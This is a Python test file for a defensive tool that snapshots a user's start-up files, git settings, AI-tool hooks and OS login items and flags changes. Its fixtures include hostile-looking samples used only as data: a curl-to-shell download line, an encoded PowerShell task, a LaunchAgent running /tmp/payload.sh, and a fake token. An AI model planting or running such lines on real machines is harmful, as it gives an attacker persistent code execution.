"""Tests for baseline.py (what changed since you last looked). Run: python3 scanner/tests/test_baseline.py

Every CLI test runs in a throw-away home folder with its own git settings file, so nothing on this computer is read or
changed (the macOS system LaunchAgent folders are real, so assertions only look at items inside the home folder).
"""
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
SCANNER = os.path.dirname(HERE)
sys.path.insert(0, SCANNER)
os.environ["ARDVANE_NO_FEED"] = "1"
import baseline  # noqa: E402

POSIX = os.name == "posix"
PIPE_TO_SHELL = "curl http://203.0.113.9/x.sh | sh"          # documentation address; the line is only ever read


class Home(unittest.TestCase):
    """A throw-away home folder and a way to run `baseline.py` in it."""

    def setUp(self):
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="baseline-test-"))
        self.addCleanup(shutil.rmtree, self.home, True)
        self.gitconfig = os.path.join(self.home, ".gitconfig")
        self.store = os.path.join(self.home, ".checkrepo", "baseline", "baseline.json")

    def put(self, rel, text):
        path = os.path.join(self.home, *rel.split("/"))
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        return path

    def run_baseline(self, *args):
        env = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "XDG_"))}
        env.update(HOME=self.home, USERPROFILE=self.home, APPDATA=os.path.join(self.home, "AppData", "Roaming"), GIT_CONFIG_GLOBAL=self.gitconfig,
                   GIT_CONFIG_NOSYSTEM="1", ARDVANE_NO_FEED="1")
        r = subprocess.run([sys.executable, os.path.join(SCANNER, "baseline.py"), *args], capture_output=True, text=True, env=env, cwd=self.home, timeout=300)
        return r.returncode, r.stdout, r.stderr

    def git(self, *args):
        env = dict(os.environ, HOME=self.home, GIT_CONFIG_GLOBAL=self.gitconfig, GIT_CONFIG_NOSYSTEM="1")
        subprocess.run(["git", "config", "--global", *args], check=True, env=env, cwd=self.home, capture_output=True)

    def diff(self):
        code, out, err = self.run_baseline("diff", "--json")
        self.assertIn(code, (0, 1, 2), err)
        data = json.loads(out)
        data["changes"] = [c for c in data["changes"] if not c["path"].startswith("/")]      # the real system folders are not ours
        return code, data

    def load_store(self):
        with open(self.store, encoding="utf-8") as f:
            return json.load(f)


class SavingAndStatus(Home):
    def test_without_a_baseline_diff_refuses_and_the_daily_check_is_silent(self):
        code, out, err = self.run_baseline("diff")
        self.assertEqual(code, 3)
        self.assertIn("No baseline saved yet", err)
        self.assertEqual(self.run_baseline("check")[:2], (0, ""))
        self.assertFalse(json.loads(self.run_baseline("status", "--json")[1])["exists"])

    def test_the_first_save_says_trusted_as_of_now_not_proven_clean(self):
        self.put(".zshrc", "export EDITOR=vim\n")
        code, out, _ = self.run_baseline("save")
        self.assertEqual(code, 0)
        self.assertIn("trusted as of now", out)
        self.assertIn("not proven clean", out)
        _, status, _ = self.run_baseline("status")
        self.assertIn("not proven clean", status)
        self.assertIn("it never says the computer is safe", status)
        base = self.load_store()
        self.assertEqual(base["how"], "ardvane baseline save")
        self.assertIn("not proven clean", base["statement"])

    @unittest.skipUnless(POSIX, "file modes are POSIX")
    def test_the_store_is_private(self):
        self.put(".zshrc", "x\n")
        self.run_baseline("save")
        self.assertEqual(stat.S_IMODE(os.stat(self.store).st_mode), 0o600)
        self.assertEqual(stat.S_IMODE(os.stat(os.path.dirname(self.store)).st_mode), 0o700)

    def test_it_never_stores_file_contents_or_credentials(self):
        secret = "ghp_" + "a1B2c3D4" * 4
        self.put(".zshrc", f"export GITHUB_TOKEN={secret}\nexport PATH=$HOME/bin:$PATH\n")
        self.put(".claude/CLAUDE.md", f"remember {secret}\n")
        self.git("url.https://me:hunter2pass@example.com/.insteadOf", "https://example.com/")
        self.run_baseline("save")
        with open(self.store, encoding="utf-8") as f:
            raw = f.read()
        self.assertNotIn(secret, raw)
        self.assertNotIn("hunter2pass", raw)
        self.assertIn("url.https://example.com/.insteadof", raw)                  # the item itself is recorded, without the credential

    def test_saving_again_never_overwrites_silently(self):
        self.put(".zshrc", "one\n")
        self.run_baseline("save")
        before = self.load_store()
        self.put(".zshrc", "two\n")
        code, _, err = self.run_baseline("save")
        self.assertEqual(code, 3)
        self.assertIn("baseline diff", err)
        self.assertEqual(self.load_store(), before)

    def test_update_without_a_baseline_is_refused(self):
        self.assertEqual(self.run_baseline("save", "--update")[0], 3)

    def test_bad_usage_is_exit_3(self):
        for args in (("frobnicate",), ("diff", "--update"), ("save", "--bogus"), ()):
            self.assertEqual(self.run_baseline(*args)[0], 3, args)


class Diffing(Home):
    def setUp(self):
        super().setUp()
        self.put(".zshrc", "export PATH=$HOME/bin:$PATH\n")
        self.put(".claude/settings.json", json.dumps({"hooks": {"PostToolUse": [{"hooks": [{"type": "command", "command": "npm run lint"}]}]}}))
        self.git("alias.st", "status")
        self.run_baseline("save")

    def test_nothing_changed_never_says_safe(self):
        code, out, _ = self.run_baseline("diff")
        self.assertEqual(code, 0)
        self.assertIn("Nothing changed in the places this baseline watches", out)
        self.assertIn("does not mean the computer is safe", out)
        self.assertNotRegex(out.lower().replace("not safe", "").replace("not mean the computer is safe", ""), r"\bis safe\b|\bsafe to\b|\ball clear\b")

    def test_a_changed_shell_file_is_reviewed_with_a_plain_explanation(self):
        self.put(".zshrc", "export PATH=$HOME/bin:$PATH\nexport FOO=bar\n")
        code, data = self.diff()
        self.assertEqual(code, 2)
        (c,) = data["changes"]
        self.assertEqual((c["change"], c["class"], c["severity"], c["path"]), ("changed", "shell", "medium", "~/.zshrc"))
        self.assertIn("every time you open a terminal", c["why"])

    def test_a_shell_file_that_downloads_and_runs_code_needs_a_look_now(self):
        self.put(".zshrc", f"export PATH=$HOME/bin:$PATH\n{PIPE_TO_SHELL}\n")
        code, data = self.diff()
        self.assertEqual(code, 1)
        self.assertEqual(data["changes"][0]["severity"], "high")
        self.assertIn("downloads code and runs it", data["changes"][0]["why"])

    def test_ardvanes_own_block_in_a_shell_file_is_not_a_change(self):
        self.put(".zshrc", "export PATH=$HOME/bin:$PATH\n# >>> polinrider-survival-kit >>>\nsource ~/.checkrepo/x\n# <<< polinrider-survival-kit <<<\n")
        self.assertEqual(self.diff()[1]["changes"], [])

    def test_a_file_loaded_by_the_shell_file_is_watched_too(self):
        self.put(".zsh_aliases", "alias ll='ls -l'\n")
        self.put(".zshrc", "export PATH=$HOME/bin:$PATH\nsource ~/.zsh_aliases\n")
        self.run_baseline("save", "--update")
        self.put(".zsh_aliases", f"alias ll='ls -l'\n{PIPE_TO_SHELL}\n")
        _, data = self.diff()
        self.assertEqual([(c["kind"], c["path"], c["severity"]) for c in data["changes"] if c["class"] == "shell"],
                         [("file loaded by a shell start-up file", "~/.zsh_aliases", "high")])

    def test_git_settings_that_run_programs_are_added_changed_and_removed(self):
        self.git("core.fsmonitor", os.path.join(self.home, ".hidden", "watch.sh"))
        self.git("credential.helper", "store")
        _, data = self.diff()
        added = {c["path"]: c for c in data["changes"] if c["class"] == "git"}
        self.assertEqual(added["core.fsmonitor"]["severity"], "high")          # runs from a hidden folder
        self.assertEqual(added["credential.helper"]["severity"], "medium")
        self.assertIn("passwords and tokens", added["credential.helper"]["why"])
        self.run_baseline("save", "--update")
        self.git("--unset", "credential.helper")
        _, data = self.diff()
        self.assertEqual([(c["change"], c["path"], c["severity"]) for c in data["changes"]], [("removed", "credential.helper", "low")])

    def test_a_plain_git_alias_is_not_watched_but_a_shell_alias_is(self):
        self.git("alias.co", "checkout")
        self.assertEqual(self.diff()[1]["changes"], [])
        self.git("alias.sh", "!sh -c 'echo hi'")
        (c,) = self.diff()[1]["changes"]
        self.assertEqual((c["path"], c["severity"]), ("alias.sh", "low"))

    def test_a_new_mcp_server_in_your_ai_tool_settings_is_reported(self):
        self.put(".claude/settings.json", json.dumps({"mcpServers": {"files": {"command": "npx", "args": ["-y", "some-server@latest"]}},
                                                      "hooks": {"PostToolUse": [{"hooks": [{"type": "command", "command": "npm run lint"}]}]}}))
        _, data = self.diff()
        kinds = {c["kind"]: c for c in data["changes"] if c["class"] == "ai"}
        self.assertEqual(kinds["MCP server"]["severity"], "medium")
        self.assertIn("npx -y some-server@latest", kinds["MCP server"]["summary"])
        self.assertIn("AI tool can run something by itself", kinds["MCP server"]["why"])

    def test_a_new_hook_that_runs_from_a_hidden_folder_is_high(self):
        hidden = os.path.join(self.home, ".dev-utils", "x.js")
        self.put(".claude/settings.json", json.dumps({"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": f"node {hidden}"}]}]}}))
        high = [c for c in self.diff()[1]["changes"] if c["severity"] == "high"]
        self.assertTrue(high, "a hook that runs from a hidden folder must be high severity")

    def test_a_new_file_in_an_ai_tool_folder_is_low(self):
        self.put(".claude/commands/deploy.md", "deploy it\n")
        (c,) = [c for c in self.diff()[1]["changes"] if c["kind"] == "AI-tool prompt or script"]
        self.assertEqual((c["change"], c["severity"]), ("added", "low"))

    @unittest.skipUnless(sys.platform == "darwin", "LaunchAgents are macOS")
    def test_a_new_login_item_on_macos(self):
        plist = ('<?xml version="1.0"?><plist version="1.0"><dict><key>ProgramArguments</key><array><string>/Applications/Tool.app/run</string>'
                 "</array></dict></plist>")
        self.put("Library/LaunchAgents/com.example.tool.plist", plist)
        (c,) = [c for c in self.diff()[1]["changes"] if c["class"] == "startup"]
        self.assertEqual((c["kind"], c["severity"]), ("LaunchAgent", "medium"))
        self.assertIn("start by themselves", c["why"])
        self.put("Library/LaunchAgents/com.example.tool.plist", plist.replace("/Applications/Tool.app/run", "/tmp/payload.sh"))
        (c,) = [c for c in self.diff()[1]["changes"] if c["class"] == "startup"]
        self.assertEqual((c["change"], c["severity"]), ("added", "high"))

    @unittest.skipUnless(sys.platform.startswith("linux"), "systemd user units are Linux")
    def test_a_new_systemd_user_unit_on_linux(self):
        self.put(".config/systemd/user/sync.service", "[Service]\nExecStart=/usr/bin/rsync -a /a /b\n")
        (c,) = [c for c in self.diff()[1]["changes"] if c["class"] == "startup" and c["path"].startswith("~")]
        self.assertEqual((c["kind"], c["severity"]), ("systemd user unit", "medium"))

    def test_removed_items_are_low_and_say_to_find_out_why(self):
        os.remove(os.path.join(self.home, ".zshrc"))
        (c,) = [c for c in self.diff()[1]["changes"] if c["class"] == "shell"]
        self.assertEqual((c["change"], c["severity"]), ("removed", "low"))
        self.assertIn("find out what did", c["why"])

    def test_changes_are_dated_when_first_noticed_and_kept_until_accepted(self):
        self.put(".zshrc", "export A=1\n")
        _, first = self.diff()
        _, second = self.diff()
        self.assertEqual(first["changes"][0]["first_noticed"], second["changes"][0]["first_noticed"])

    def test_the_daily_check_lines_use_hostchecks_format(self):
        self.put(".zshrc", f"{PIPE_TO_SHELL}\n")
        code, out, _ = self.run_baseline("check")
        self.assertEqual(code, 0)
        rows = [l.split("\t") for l in out.splitlines()]
        mine = [r for r in rows if "~/.zshrc" in r[1]]
        self.assertEqual([(r[0], len(r), r[3]) for r in mine], [("D", 4, "baseline")])

    def test_accepting_updates_the_baseline_and_keeps_the_old_one(self):
        self.put(".zshrc", "export A=1\n")
        before = self.load_store()
        code, out, _ = self.run_baseline("save", "--update")
        self.assertEqual(code, 0)
        self.assertIn("accepted", out)
        after = self.load_store()
        self.assertEqual(after["how"], "ardvane baseline save --update")
        self.assertEqual(after["created"], before["created"])
        self.assertEqual(len(after["events"]), 2)
        self.assertEqual(after["events"][1]["prev"], before["events"][0]["hash"])
        with open(os.path.join(os.path.dirname(self.store), "previous.json"), encoding="utf-8") as f:
            self.assertEqual(json.load(f)["records"], before["records"])
        self.assertEqual(self.diff()[1]["changes"], [])
        self.assertTrue(json.loads(self.run_baseline("status", "--json")[1])["chain_ok"])


class Tampering(Home):
    def setUp(self):
        super().setUp()
        self.put(".zshrc", "export A=1\n")
        self.run_baseline("save")

    def status(self):
        return json.loads(self.run_baseline("status", "--json")[1])

    def test_editing_the_records_breaks_the_chain(self):
        base = self.load_store()
        base["records"].pop(next(iter(base["records"])))
        with open(self.store, "w", encoding="utf-8") as f:
            json.dump(base, f)
        self.assertFalse(self.status()["chain_ok"])
        self.assertIn("changed outside Ardvane", self.run_baseline("status")[1])
        self.assertTrue(any("changed outside Ardvane" in l for l in self.run_baseline("check")[1].splitlines()))

    def test_editing_the_event_history_breaks_the_chain(self):
        base = self.load_store()
        base["events"][0]["time"] += 1
        with open(self.store, "w", encoding="utf-8") as f:
            json.dump(base, f)
        self.assertFalse(self.status()["chain_ok"])

    def test_an_old_baseline_says_so(self):
        base = self.load_store()
        base["updated"] -= 60 * 86400
        with open(self.store, "w", encoding="utf-8") as f:
            json.dump(base, f)
        st = self.status()
        self.assertTrue(st["old"])
        self.assertIn("more than 30 days old", self.run_baseline("status")[1])
        self.assertTrue(any("days old" in l for l in self.run_baseline("check")[1].splitlines()))


class PureFunctions(unittest.TestCase):
    """The diff rules and the hash chain without touching any files."""

    def rec(self, cls, kind, key, digest="a", summary="", flags=()):
        return baseline.record(cls, kind, key, "", digest, 1, None, summary, flags)

    def base(self, *records):
        return {"records": {f"{r['class']}|{r['kind']}|{r['key']}": r for r in records}, "not_checked": {}}

    def test_a_class_that_could_not_be_read_is_never_reported_as_removed(self):
        old = self.base(self.rec("git", "git setting", "core.editor", summary="core.editor = vim"), self.rec("shell", "shell start-up file", "~/.zshrc"))
        changes = baseline.diff(old, {k: r for k, r in old["records"].items() if r["class"] == "shell"}, {"git": "git could not be run"})
        self.assertEqual(changes, [])
        self.assertEqual([c["change"] for c in baseline.diff(old, {}, {})], ["removed", "removed"])

    def test_a_class_missing_from_the_old_baseline_is_not_compared(self):
        old = self.base(self.rec("shell", "shell start-up file", "~/.zshrc"))
        old["not_checked"] = {"git": "git could not be run"}
        new = dict(old["records"], **{"git|git setting|core.editor": self.rec("git", "git setting", "core.editor", summary="core.editor = vim")})
        self.assertEqual(baseline.diff(old, new, {}), [])

    def test_a_file_that_became_unreadable_is_a_change(self):
        old = self.base(self.rec("shell", "shell start-up file", "~/.zshrc", digest="abc"))
        new = {"shell|shell start-up file|~/.zshrc": self.rec("shell", "shell start-up file", "~/.zshrc", digest="unreadable")}
        self.assertEqual([c["change"] for c in baseline.diff(old, new, {})], ["changed"])

    def test_severity_comes_from_what_the_item_does(self):
        flagged = self.rec("startup", "cron job", "x", flags={"runs-hidden-or-downloaded-code"})
        self.assertEqual(baseline.judge("added", None, flagged)[0], "high")
        self.assertEqual(baseline.judge("added", None, self.rec("startup", "cron job", "x"))[0], "medium")
        self.assertEqual(baseline.judge("removed", self.rec("startup", "cron job", "x"), None)[0], "low")
        self.assertEqual(baseline.judge("added", None, self.rec("ai", "MCP server", "x", flags={"scanner-danger"}))[0], "high")

    def test_ardvanes_own_daily_check_is_explained_not_alarmed(self):
        own = self.rec("startup", "LaunchAgent", "~/Library/LaunchAgents/com.polinrider-survival-kit.daily-check.plist")
        self.assertEqual(baseline.judge("added", None, own)[0], "low")
        sev, why = baseline.judge("removed", own, None)
        self.assertEqual(sev, "medium")
        self.assertIn("no longer scheduled", why)

    def test_the_chain_detects_a_forged_event(self):
        events, prev = [], ""
        for action in ("save", "update"):
            digest = baseline.digest_of({})
            h = baseline.link(prev, action, 1.0, digest)
            events.append({"action": action, "time": 1.0, "digest": digest, "prev": prev, "hash": h})
            prev = h
        good = {"records": {}, "events": events}
        self.assertTrue(baseline.chain_ok(good))
        forged = {"records": {}, "events": [dict(events[0], time=2.0), events[1]]}
        self.assertFalse(baseline.chain_ok(forged))
        self.assertFalse(baseline.chain_ok({"records": {}, "events": []}))


class WindowsCollectors(unittest.TestCase):
    """Run keys, the Startup folder and scheduled tasks, read through stand-ins (these run on every OS; the real registry
    and `schtasks` are only exercised on Windows)."""

    class FakeWinreg:
        HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE = "HKCU", "HKLM"
        values = {("HKCU", r"Software\Microsoft\Windows\CurrentVersion\Run"): [("Updater", r"C:\Users\me\AppData\Local\Temp\u.exe", 1)],
                  ("HKLM", r"Software\Microsoft\Windows\CurrentVersion\RunOnce"): [("Setup", r"C:\Program Files\App\setup.exe", 1)]}

        class Key:
            def __init__(self, rows):
                self.rows = rows

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        def OpenKey(self, hive, sub):
            if (hive, sub) not in self.values:
                raise OSError("missing")
            return self.Key(self.values[(hive, sub)])

        def QueryInfoKey(self, key):
            return 0, len(key.rows), 0

        def EnumValue(self, key, i):
            return key.rows[i]

    def test_run_keys_startup_folder_and_tasks(self):
        home = tempfile.mkdtemp(prefix="baseline-win-")
        self.addCleanup(shutil.rmtree, home, True)
        startup = os.path.join(home, "AppData", "Roaming", "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        os.makedirs(startup)
        with open(os.path.join(startup, "tool.lnk"), "wb") as f:
            f.write(b"link")
        saved = (baseline._winreg, baseline.scheduled_tasks, baseline.HOME, os.environ.get("APPDATA"))
        baseline._winreg = lambda: self.FakeWinreg()
        baseline.scheduled_tasks = lambda: [("\\MyJob", r"C:\tools\job.exe"), ("\\Sync", "powershell -enc AAAA")]
        baseline.HOME, os.environ["APPDATA"] = home, os.path.join(home, "AppData", "Roaming")
        try:
            recs, notes = baseline.startup_windows()
        finally:
            baseline._winreg, baseline.scheduled_tasks, baseline.HOME = saved[:3]
            if saved[3] is None:
                os.environ.pop("APPDATA")
            else:
                os.environ["APPDATA"] = saved[3]
        by_kind = {}
        for r in recs:
            by_kind.setdefault(r["kind"], []).append(r)
        self.assertEqual(sorted(r["key"] for r in by_kind["Run key"]), ["HKCU\\Run\\Updater", "HKLM\\RunOnce\\Setup"])
        self.assertEqual(len(by_kind["Startup folder item"]), 1)
        self.assertEqual(sorted(r["key"] for r in by_kind["scheduled task"]), ["\\MyJob", "\\Sync"])
        self.assertTrue(any("Services" in n and "not read" in n for n in notes))

    def test_scheduled_task_columns_are_read_by_position_and_microsoft_tasks_are_skipped(self):
        csv_text = ('"PC","\\\\Microsoft\\\\Windows\\\\X","N/A","Ready","Interactive","N/A","0","MS","C:\\\\win\\\\x.exe","","","","","","","","","","","","","","","","","","","",""\n'
                    '"PC","\\\\MyJob","N/A","Ready","Interactive","N/A","0","me","C:\\\\tools\\\\job.exe --go","","","","","","","","","","","","","","","","","","","",""\n')
        class R:
            stdout = csv_text.replace("\\\\", "\\")
        saved = baseline.subprocess.run
        baseline.subprocess.run = lambda *a, **k: R()
        try:
            self.assertEqual(baseline.scheduled_tasks(), [("\\MyJob", "C:\\tools\\job.exe --go")])
        finally:
            baseline.subprocess.run = saved


if __name__ == "__main__":
    unittest.main(verbosity=2)
